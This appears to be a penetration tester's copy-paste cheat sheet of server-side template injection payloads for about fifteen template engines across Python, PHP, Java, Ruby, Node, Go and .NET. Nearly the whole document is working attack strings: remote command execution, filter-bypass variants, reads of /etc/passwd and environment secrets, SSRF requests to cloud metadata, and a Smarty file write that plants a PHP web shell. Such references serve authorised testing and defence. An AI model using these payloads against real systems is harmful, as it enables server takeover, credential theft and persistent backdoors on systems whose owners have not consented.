# Payload library & cheat sheet

Copy-paste payloads organized **per engine** (detect → confirm → RCE) and **per goal**.
Replace `id` with a scoped command and `‹YOUR-OOB-HOST›`/`‹YOUR-HOST›` with your own
infra. All confirmed benign (`7*7`, `id`, `sleep`). Cross-check the engine first (`01`).

Legend: `‹…›` placeholder · `▸` technique · `⚑` gotcha · `★` high-signal.

---

## Fingerprint one-liners

```
Polyglot:         aaa${7*7}bbb{{7*7}}ccc<%=7*7%>ddd#{7*7}eee*{7*7}fff@(7*7)ggg~{}hhh
Jinja2 vs Twig:   {{7*'7'}}          → 7777777 Jinja2 | 49 Twig
${} family:       ${7*7}             → 49 Freemarker/Velocity/Mako/Smarty/Thymeleaf/JSP
Ruby/EJS:         <%= 7*7 %>         → 49
Pug/Slim/Haml:    #{7*7}             → 49
Razor:            @(7*7)             → 49
Smarty:           {$smarty.version}  ·  a{*c*}b → ab
Go:               {{.}}  ·  {{printf "%d" 1337}} → 1337
Code-context:     ‹v›}}{{7*7}}  ·  ‹v›'}}{{7*7}}  ·  ‹v›%><%=7*7%>  ·  ‹v›"]}${7*7}
```

---

## Python

### Jinja2 (Flask)
```
Confirm:  {{7*7}}  {{7*'7'}}  {{config}}  {{cycler}}
RCE ★:    {{lipsum.__globals__['os'].popen('id').read()}}
RCE:      {{cycler.__init__.__globals__.os.popen('id').read()}}
RCE:      {{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}
RCE:      {{config.__class__.__init__.__globals__['os'].popen('id').read()}}
RCE:      {{''.__class__.__mro__[1].__subclasses__()[‹N›]('id',shell=True,stdout=-1).communicate()}}
No dot:   {{''['__class__']['__mro__'][1]['__subclasses__']()}}
|attr:    {{()|attr('__class__')|attr('__base__')|attr('__subclasses__')()}}
No _:     {{lipsum|attr('\x5f\x5fglobals\x5f\x5f')}}
No {{ :   {% print(lipsum.__globals__['os'].popen('id').read()) %}
File read:{{get_flashed_messages.__globals__.__builtins__.open('/etc/passwd').read()}}
Env:      {{lipsum.__globals__.os.environ}}
Sandbox:  {{ ("{0.__init__.__globals__}"|attr("format"))(cycler) }}   # CVE-2024-56326/2025-27516
```

### Mako
```
<%import os%>${os.popen('id').read()}
${self.module.cache.util.os.popen('id').read()}
${__import__('os').popen('id').read()}
```

### Tornado
```
{% import os %}{{ os.popen('id').read() }}
{{ handler.settings }}
```

### Django (sandboxed — info-disc)
```
{{settings}}  {{request}}  {% debug %}   # RCE only via a vulnerable custom tag
```

---

## PHP

### Twig
```
Confirm:  {{7*7}}  {{7*'7'}}→49  {{_self}}
RCE ★:    {{['id']|map('system')|join}}
RCE:      {{['id']|filter('system')}}
RCE:      {{['id',0]|sort('passthru')}}
RCE:      {{['id']|reduce('system','')}}
Twig 1.x: {{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
File read:{{source('/etc/passwd')}}   {{include('/etc/passwd')}}
SSRF:     {{source('http://169.254.169.254/latest/meta-data/')}}
```

### Smarty
```
Confirm:  {$smarty.version}   {math equation="7*7"}
RCE:      {php}echo `id`;{/php}    {system('id')}    {if passthru('id')}{/if}
File read:{self::getStreamVariable("file:///etc/passwd")}
File write:{Smarty_Internal_Write_File::writeFile($SCRIPT_NAME,"<?php passthru($_GET['cmd']);?>",self::clearConfig())}
```

### Blade (needs Blade::render)
```
@php system('id'); @endphp        {!! system('id') !!}
```

---

## Java / JVM

### Freemarker
```
Confirm:  ${7*7}   <#assign x=1>${x}
RCE ★:    <#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
RCE:      ${"freemarker.template.utility.Execute"?new()("id")}
RCE:      <#assign oc="freemarker.template.utility.ObjectConstructor"?new()>${oc("java.lang.ProcessBuilder",["id"]).start()}
Alt stx:  [#assign ex="freemarker.template.utility.Execute"?new()][=ex("id")]
SSRF:     <#include "http://169.254.169.254/latest/meta-data/">
```

### Velocity
```
Confirm:  #set($x=7*7)$x
RCE ★:    #set($x=$class.inspect("java.lang.Runtime").type.getRuntime().exec("id"))$x.waitFor()
Read-back:#set($s=$class.inspect("java.lang.String").type)#set($p=$class.inspect("java.lang.Runtime").type.getRuntime().exec("id"))#set($i=$p.getInputStream())#foreach($b in [1..$i.available()])$s.valueOf($i.read())#end
```

### Thymeleaf / SpringEL
```
Confirm:  [[${7*7}]]   __${7*7}__::.x
RCE ★:    __${T(java.lang.Runtime).getRuntime().exec("id")}__::.x
RCE+read: __${new java.util.Scanner(T(java.lang.Runtime).getRuntime().exec("id").getInputStream()).next()}__::.x
Inline:   [[${T(java.lang.Runtime).getRuntime().exec('id')}]]
SpringEL: #{T(java.lang.Runtime).getRuntime().exec('id')}
No T():   new java.lang.ProcessBuilder({'id'}).start()
URL-enc:  __$%7bT(java.lang.Runtime).getRuntime().exec(%22id%22)%7d__::.x
```

### Groovy
```
${"id".execute().text}
${new ProcessBuilder(['id']).start().text}
${x=new String();for(i in[105,100]){x+=((char)i).toString()};x.execute().text}   # no quotes
```

---

## Ruby
```
ERB:  <%= `id` %>   <%= %x(id) %>   <%= system('id') %>   <%= IO.popen('id').read %>   <%= File.read('/etc/passwd') %>
Slim: #{`id`}       ruby: `id`
Haml: #{`id`}       = `id`          != `id`
```

---

## JavaScript / Node
```
Nunjucks ★: {{range.constructor("return global.process.mainModule.require('child_process').execSync('id')")()}}
Pug:        #{global.process.mainModule.require('child_process').execSync('id')}
Pug code:   - var x = global.process.mainModule.require('child_process').execSync('id')
EJS:        <%= global.process.mainModule.require('child_process').execSync('id') %>
EJS opts:   ?settings[view options][outputFunctionName]=x;process.mainModule.require('child_process').execSync('id');//
doT:        {{=global.process.mainModule.require('child_process').execSync('id')}}
Lodash:     <%= global.process.mainModule.require('child_process').execSync('id') %>
Generic:    {{''.constructor.constructor('return process.mainModule.require("child_process").execSync("id")')()}}
Handlebars: {{#with "s" as |s|}}{{#with (lookup s.sub "constructor") as |c|}}{{c.constructor "return process.mainModule.require('child_process').execSync('id')"}}{{/with}}{{/with}}
File read:  {{range.constructor("return global.process.mainModule.require('fs').readFileSync('/etc/passwd','utf8')")()}}
```

---

## Go
```
Dump:    {{.}}   {{printf "%+v" .}}
Field:   {{.Secret}}   {{.Config.DBPassword}}
Method:  {{.System "id"}}   {{call .Exec "id"}}     # only if such a method exists
XSS:     {{.}}  with <script>…</script>  (text/template only; html/template escapes)
```

---

## .NET (Razor)
```
@(7*7)
@{ System.Diagnostics.Process.Start("cmd","/c id"); }
@System.Diagnostics.Process.Start("/bin/bash","-c \"id\"")
```

---

## By goal (engine-agnostic index)

| Goal | Where to look |
|---|---|
| Just confirm eval | Fingerprint one-liners (top) + `01` |
| RCE for engine X | this file, engine section + `04`/`05`/`06` |
| No quotes / no `_` / no `{{` | `07` §1 and per-engine no-quote lines above |
| Sandbox present | `07` §2–§7 (+ version-check CVEs) |
| No output (blind) | `08` (sleep + OOB) |
| File read / write | `09` §2/§4 |
| SSRF / cloud metadata | `09` §3 |
| Config / secret leak | `09` §1 |

> ⚑ A scanner/grep "match" is not execution. Confirm `{{7*7}}→49` in the raw response,
> then run **one** benign escalation payload. Keep everything in scope.
